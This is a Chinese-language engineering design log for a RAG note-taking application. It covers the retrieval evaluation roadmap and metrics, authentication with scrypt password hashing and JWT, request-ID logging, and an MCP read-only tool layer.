| 6 | ~~**脚本标准化**~~：`check_retrieval.py` 按锚点判定，输出逐条 `per-case.jsonl` + 汇总 `.json`，带 `failure_reason` | 调参可横向比较 | ✅ 2026-11-19（`2026-11-19-pure-vector`） |
| 7 | ~~**答案级抽查 10 条**：角标引用的段落是否真能支撑回答、有无幻觉、负问题是否拒答~~ | 引用可能指错，比指标虚高更难堪 | ✅ 2026-11-20（判据脚本化）|
| 8 | **pytest 最小集**：切分主规则 / 用户向量隔离 / 阈值过滤 / 上传限制 / 删文档两表一致 / 检索失败降级 / sources 传递与持久化 | 前 7 步踩的坑，一半是它能拦的 | 评测判定已有 20 条；业务测试待补 |
| 9 | ~~**证据集 + 覆盖率口径**：5 条计数题扩成多证据；新增 Coverage@k / AllHit@k；`chunk_recall` 改为「任一证据命中」~~ | 单锚点会把"答出 1/4"判成命中 | ✅ 2026-11-22 |
| 10 | ~~**回归门禁**：`run_all.py` + 基线快照 + 阈值退出码（0/1/2）~~ | 防静默退化 | ✅ 2026-11-22 |
| 11 | ~~**生成层评测常态化**：judge 补用户问题 + 3 轮方差；RAGAS 补 per_run/mean/min/max；audit 改每题独立会话~~ | 生成层没版本化，退化看不见 | ✅ 2026-11-22 |
| 12 | 阶段 2 剩余三件套：Redis / 幂等 / 日志（pytest 已提前到第 8 步） | 工程能力（2026-12） |
| 13 | ~~**按节回填接生产**：blind top1，`RAG_SECTION_EXPAND` 默认开；三条判据全过（AllHit 78.3%、faithfulness +2.0 点、长度 +4.7%）~~<br>**11-24 窗口 1→2**：连贯性 51.8%→58.7%，生成层三项全正 | RAG 收尾 | ✅ 2026-11-23 |
| 14 | **Agent 阶段**：~~计划接口（generate/confirm/current）~~ → 改为**聊天内确认卡**（11-26 改道） | 见 §4.2 / §4.3 / ADR-012 / **§11.4 缺口清单** | ⚠️ 进行中：工具与确认已落地，计划闭环缺 `edit`、P5 评测未开始 |

⚠️ **第 4 步的检索三态**（必须分开记，否则复盘会误判）：

| 状态 | 触发 | chunks | trace | 前端 | sources |
|---|---|---|---|---|---|
| `ok` | 检索成功且有命中 | 非空 | 正常记 | 无提示 | ✅ 推 |
| `empty` | 检索成功但全被阈值过滤 | `[]` | 正常记（含阈值） | **无提示**（正常情况） | ❌ 不推 |
| `degraded` | 检索抛异常（超时/429/5xx） | `[]` | `status=degraded` + `error` | 提示"资料检索暂时不可用" | ❌ 不推 |

⭐ `empty` 和 `degraded` 的 chunks 都是空，**只有 trace 里的 `status` 能区分**。混在一起记，看 trace 会以为是检索质量差，实际是 API 抖了一下 —— 据此调阈值就调错方向了。

⚠️ **第 6 步逐条结果的 `failure_reason` 枚举**（直接对应"下一步改什么"）：

| 值 | 含义 | 下一步 |
|---|---|---|
| `anchor_not_in_corpus` | 锚点在库里压根不存在 | **标注错了**，先修标注别改检索 |
| `doc_recalled_anchor_missed` | 对的文档进来了，但对的那段没进 | 切分太碎 / 缺标题上下文 / 需相邻 chunk 合并 |
| `ranked_below_k` | 对的那段召回了，但排在 top-k 之后 | 排序问题 → 上下文增强 / 重排 |
| `no_recall` | 一条都没召回 | 阈值过高 / 语义表达差异 → 查询改写 |
| `all_irrelevant` | 负样本却召回了内容 | 阈值不足 / 缺拒答约束 |
| `doc_not_in_topk` | **没标锚点的题**，对的文档都没进 top-k | 看问法 / 切分；或补锚点才能细判 |

⚠️ **93.5% 的准确口径**（2026-11-19 实测确认）：它是**文档级**指标，判据是"文件名包含关键词"，不是证据段落命中。

**⭐ 2026-11-19 用锚点实测后，之前的两个担心只成立一半：**

| 原判断 | 实测 | 结论 |
|---|---|---|
| 「93.5% 严重虚高，chunk 级会大幅下降」 | chunk 级 **92.9%**（13/14），只低 0.6 点 | ❌ **假设被推翻**：召回能力本身就到位 |
| 「4 段全来自同文档、但没一段是答案」是普遍现象 | 14 条里只发生 **1 次**（`rag-019`，锚点排第 5） | ⚠️ 是真实存在但**不普遍** |
| — | **MRR 仅 0.73、Top-1 准确率仅 57%**（8/14） | ✅ **真正的短板在这里**：找得到，但经常不在第一位 |

⚠️ **样本量限制**：只有 14/31 条正样本标了锚点，**一条题就是 7 个百分点**。92.9% 的置信度有限，补到 25 条以上才算稳。别把这个数字当定论对外讲。

⚠️ **三条失败的真实原因（2026-11-19）**：
- `rag-005`「状态有几种写法」→ 正确文档排到**第 17 名**，召回的是「06_State 的**四种形态**」而期望「03_State 的**三种实现**」—— **语义撞车**，是纯向量检索的典型死穴
- `rag-010`「人工确认后节点会重跑吗」→ 正确文档排第 5，差一名
- `rag-019`「两路检索怎么合并」→ 文档对了，但我标的锚点段排第 5（前 4 条是同文档的其他段）。**也可能是标注偏严**：该题的概述段其实也能答

⚠️ **分档指标的适用边界**（2026-11-19 核实数据后定）：第 6 步脚本可以输出 NDCG / Top-1 分档 / 每类问题 Recall，但**在每档样本量到 20 条以前不拿它做决策**：

- 36 条里带 `query_type` 的：**0 条**（第 5 步才补），分档前先得分类
- 31 条正样本里 **30 条只有一个 `expect`** → 单相关项时 NDCG 与 MRR 排序完全一致，NDCG 是冗余指标
- 每档 8~10 条时，一条题翻转 = 10~12 个百分点 —— 那是抽样噪声，不是信号

⚠️ **标注集不用自建 v1/v2 文件**：`rag-cases-v1.jsonl` 已经在 git 里，`git log -p` 能看到每次改了什么、为什么。代号保留在文件名里当"结构版本"（字段变了才升级），**日常改题不升版本号**。

⚠️ **上传转异步不在这四步里** —— 触发条件是"单次处理 > 60 秒"，现在最大文件 0.77 秒。见 ADR-009。

⚠️ **两条已知技术债**：
1. `parse_file` 是同步函数，大 PDF 会阻塞事件循环 → 解药是 `run_in_threadpool`，多用户时再做
2. 扫描版 PDF 解析出空文本，现在只返回 400，**不写 `status='failed'` 行**（写它要另开事务）

### 相关文档

- 接口契约：`docs/API.md` v3.23（§2 计划 SSE 的 `thread_id` 语义与 `confirm` 三态 —— ⚠️ **已标注未实现**；§4.6.1 确认卡 `pending`/`resume`；§4.10 列表 / §4.11 上传 / §5.9 文档表 / §7 鉴权含 §7.1.1 注册 / §5.10 `df_user`）
- ⭐ **Agent 阶段设计与缺口**：`docs/AGENT.md`（§1 目标与七条硬指标 / §5 图形状与施工顺序 / §6 留痕与降级 / §13 变更记录）
- 切分策略：`docs/RAG_CHUNKING.md`
- 评测方法论（为什么"找到"≠"够用"）：`docs/RAG_EVAL.md`
- Docker 学习笔记：`E://mjxstudy//06_Linux与部署//04_Docker实战.md`

## 12. 鉴权：密码哈希 + JWT（2026-11-24 起）

### 12.1 为什么必须做

改造前所有接口共用 `user_id = 1`（`get_current_user_id` 直接返回常量），
意思是：不登录就能读写全部数据，所谓多租户只是名义上的。
这一节记录把这条后门换成真 JWT 的取舍与实测数据。

### 12.2 密码哈希（`core/security.py`）

| 项 | 取值 | 理由 |
| --- | --- | --- |
| 算法 | scrypt `n=2**14, r=8, p=1` | 故意慢 + 吃内存（约 16 MB/次），抹平 GPU 的并行优势 |
| 盐 | 16 字节随机（`os.urandom`），每用户独立 | 防彩虹表；同密码不同用户 → 不同哈希 |
| 存储格式 | `盐hex:哈希hex`（161 字符） | 验证时必须重建同一个 `(密码, 盐)` 二元组 |
| 比较 | `hmac.compare_digest` | 恒定时间，防时序攻击 |

⚠️ **一个容易说错的概念**：scrypt 本身是**确定性**的 —— 同一组 `(密码, 盐)` 算两次结果完全一致。
"同一密码两次哈希不同"的唯一原因是 `hash_password()` 每次换新盐。
说"哈希算法本身是随机的"是错的；正确说法是"加了盐之后，实际输入是 `(密码, 盐)` 二元组"。

⚠️ **实测成本（会影响容量规划，必须带解释器版本）**：同一台机器、同一组参数，只换 Python：

| 运行时 | 单次耗时 |
| --- | --- |
| 项目 venv（Python 3.12.14 / OpenSSL 3.5.8） | **约 137 ms** |
| 系统 Python 3.14.6 / OpenSSL 3.5.7 | 约 29 ms |

两者差 4.7 倍。**报这个数必须写清解释器版本**，否则不同人测出来对不上。
按项目运行时算：单核约 **7 次/秒** —— 所以登录接口必须限流；
`n` 也不要再往上调（`2**15` 在 3.12 下约 270ms+，登录开始有感）。

### 12.3 用户名枚举：别让响应时间把账号卖了

如果"用户不存在"直接返回、存在才跑 `verify_password`，响应时间是 **0 ms vs 137 ms**，
攻击者拿用户名列表逐个试就能区分，等于免费获得"哪些账号真实存在"。

做法：启动时预置一个 `DUMMY_HASH`（对随机密码做一次 `hash_password`）；
用户查不到时也照样跑一次 `verify_password(输入, DUMMY_HASH)` 把时间花掉，再返回统一的 401。
错误文案也必须统一成"用户名或密码错误"，不能拆成两句分别提示。

### 12.4 JWT（`create_access_token` / `decode_token`）

`header.payload.signature` 三段，用两个点分隔。**前两段是 Base64URL，不是加密**，任何人可读到明文。

| 项 | 取值 | 理由 |
| --- | --- | --- |
| 算法 | HS256（对称签名） | 签发与校验同一把密钥，部署简单；代价是密钥泄露 = 可冒充任意用户 |
| 有效期 | 120 分钟（`JWT_EXPIRE_MINUTES`） | JWT 无状态、**无法单独撤销**，有效期是唯一的安全边 |
| payload | `sub` / `name` / `iat` / `exp` | 只放非敏感信息；`sub` 是租户隔离键 |
| 校验 | `algorithms=["HS256"]` + `options={"require": ["exp","sub"]}` | 锁死算法（防 `alg=none`），缺字段直接拒 |

**密钥的唯一职责是防篡改 / 防伪造**：攻击者能读 payload、也能改，
但改完签名对不上 → `InvalidSignatureError`；没有密钥也签不出能通过校验的 token。
**唯一"强制全体下线"的手段是轮换密钥**（换掉 `.env` 里那一行 → 所有已签发 token 立刻失效）。

**为什么 JWT 不加盐**（"JWT 故意不用盐"这个说法不准确）：
盐防的是**预计算表 / 彩虹表**，前提是输入空间小且可枚举（人类密码就那么几亿种）。
HS256 的密钥是 256 bit 随机数，不存在可预计算的字典，盐没有作用对象。
技术上也可以在 token 里带盐，但那会破坏 RFC 7515 的互操作
（所有 JWT 库、网关都按 `signature = f(b64(header) + "." + b64(payload), key)` 实现）。
需要 token 唯一性时用标准 claim `jti`，不要往签名机制里塞盐。

### 12.5 ⚠️ 两个实现深坑（都实际踩到）

1. **`SecretStr` 不能直接传给 PyJWT**
   `jwt.encode(..., settings.jwt_secret, ...)` 会抛 `TypeError: Expected a string or bytes value`。
   必须写 `settings.jwt_secret.get_secret_value()`。
2. **`sub` 必须是字符串**
   `"sub": 1`（int）**签发会静默成功**，但 `jwt.decode` 抛
   `InvalidSubjectError: Subject must be a string` —— token 发出去永远用不了，
   而签发那一刻不报错，最难查。RFC 7519 规定 `sub` 类型是 StringOrURI。
   取用时再 `int(payload["sub"])`。

### 12.6 现状（2026-11-24 收尾）

**已完成**

| 项 | 状态 |
| --- | --- |
| `df_user` 表 + 迁移 `09ad02c8802a` | ✅ 已落库 |
| `core/security.py`：scrypt 哈希 + JWT 签发/校验 | ✅ |
| `POST /auth/login`（含假哈希防枚举） | ✅ 实测两条失败路径均 141ms |
| `POST /auth/register`（`ALLOW_SIGNUP` 开关，默认关） | ✅ |
| `get_current_user_id` 只认 Bearer | ✅ **`X-User-Id` 回退分支已删** |
| 前端登录/注册页 + `Authorization` 注入 + 401 回登录页 | ✅ |
| `audit_answers.py` 迁到 token（`DF_TOKEN` / `DF_USERNAME`+`DF_PASSWORD`） | ✅ |
| 跨租户隔离（1 号 vs 2 号账号） | ✅ 实测 82 vs 0 篇文档、3 vs 1 个空间 |

**还没做 / 明确不做**

| 项 | 说明 |
| --- | --- |
| 登录接口限流 | 单机自用暂不做；`ALLOW_SIGNUP` 打开前应该先补（单核约 7 次/秒） |
| `is_active=false` 立即踢人 | 无状态方案的已知缺陷，最长 120 分钟窗口；要解决见 §12.4 的 `token_version` 方案 |
| 401 的 `WWW-Authenticate` 头 | 见 §6.1，暂缓 |
| 改密码接口 | 不提供，用 `scripts/set_password.py` |

⚠️ **一条必须记住的回归断言**：`GET /spaces` 带 `X-User-Id: 1` 不带 token **必须 401**。
改回 200 就说明后门复活了。

### 12.7 相关文档

- 接口契约：`docs/API.md` v3.22 §7 鉴权（登录 / 注册 / 401 两种 code / `X-User-Id` 已废除）、§5.10 `df_user`
- 异常类与统一注册：本文 §6 与 §6.1
- 实现陷阱的现场记录：§12.5（`SecretStr`、`sub` 必须是字符串）

## 13. 日志与请求追踪（2026-11-24）

**目标一条**：错误响应体里的 `request_id`，能在日志里 grep 到同一个值。
否则用户报 `req_8f3a1c2d`，你在日志里搜不到，线索断在那里。

### 13.1 实现（`core/logging.py` + `middleware.py`）

| 组件 | 作用 |
| --- | --- |
| `request_id_var: ContextVar[str]` | 当前请求的 id，默认 `"-"`（启动/脚本/定时任务等无请求场景） |
| `RequestIdFilter` | 挂在 **handler** 上，把 `request_id_var.get()` 塞进每条 `LogRecord` |
| `setup_logging(level)` | `dictConfig` 一份 console handler，写 stdout（容器由 Docker 收集） |
| `request_id_middleware` | `set(rid)` → `try/finally` → `reset(token)` |

⚠️ **为什么用 `ContextVar` 而不是 `request.state`**：`logger.warning(...)` 可能发生在
service / repo / 中间件里，那些地方拿不到 `Request` 对象。`ContextVar` 是"当前异步上下文里的
全局变量"，同一请求的上下游都读得到，不同请求（不同 task）天然隔离。

⚠️ **`finally` 里的 `reset(token)` 不能省**：异步上下文会被复用，不还原的话 id 会串到后续请求上。
验证方式：连续打两个请求，两条日志的 id 必须不同。

⚠️ **`dictConfig` 必须写 `disable_existing_loggers: False`**：不写会把 uvicorn / httpx 等
已存在的 logger 静默禁用 —— 最经典的配日志事故，表现为"访问日志突然全没了"。

### 13.2 日志纪律（硬规矩）

- **永远不打印**：请求体、`Authorization` 头、密码/哈希、`exc.errors()` 全文（每项都带 `"input": <原文>`）。
- 校验失败只打**字段名**：`参数校验失败 /api/v1/auth/login: [('body','password')]`。
- 数据库冲突只打类型 + `str(exc.orig)[:200]`（`orig` 里可能带 SQL 与参数值）。
- **业务异常（401/404/409）不打 warning**：那是预期内的正常分支，打了只会把真问题埋掉。
  只有 ② 参数校验、③ 约束冲突、④ 未捕获异常才记日志。

### 13.3 已知限制

1. **`uvicorn.access` 的访问日志没有 request_id** —— 它用 uvicorn 自己的 formatter。
   要统一得替换 `log_config`，收益小、风险大（容易把访问日志搞没），**不做**。
   业务日志有 id，够定位。
2. **Windows 控制台的编码是 GBK**：日志里的中文经管道/重定向后可能显示成乱码，
   但容器里是 UTF-8，不影响线上。要看的话 `chcp 65001`。
3. **`LOG_LEVEL` 之前是死配置**（字段存在、无人使用），本次随 `run.py` 调用 `setup_logging` 生效。

### 13.4 怎么验证

```powershell
$env:PORT="8000"; uv run python run.py
# 另一个窗口打一个会失败但会被记日志的请求（缺字段 → 422）
uv run --with httpx python -c "import httpx; r=httpx.post('http://127.0.0.1:8000/api/v1/auth/login', json={'username':'xiaoxin'}); print(r.json()['error']['request_id'])"
# 到服务端窗口 grep 这个 id，应能命中一行 WARNING
```

## 14. MCP 只读工具层（2026-12-05）

目标：把笔记 / 计划 / 统计的只读能力从 Agent 进程拆出去，同时保持现有图、确认卡、评测不变。

```text
Agent → McpToolBox → MCP Server → PostgreSQL
                  └→ 本地 ToolBox（fallback）
```

- MCP Server：`src/deepfocus/mcp/`，5 个只读工具；
- 动态目录：`tools/list` → `ToolSpec` → LangChain proxy tools；
- 动态执行：`build_graph(checkpoint, tools)` + `Runtime.graph_for(tools)`；
- 身份：5 分钟 MCP JWT（`aud=deepfocus-mcp`，只读 scope）；
- 同空间解析：`read_note` / `note_meta` 支持完整路径 / basename / 短标题；
- 默认 `MCP_ENABLED=false`，失败可回退本地。

详细设计、图、配置与限制见 [`docs/MCP.md`](MCP.md)。

![MCP 拓扑](images/mcp-architecture.svg)
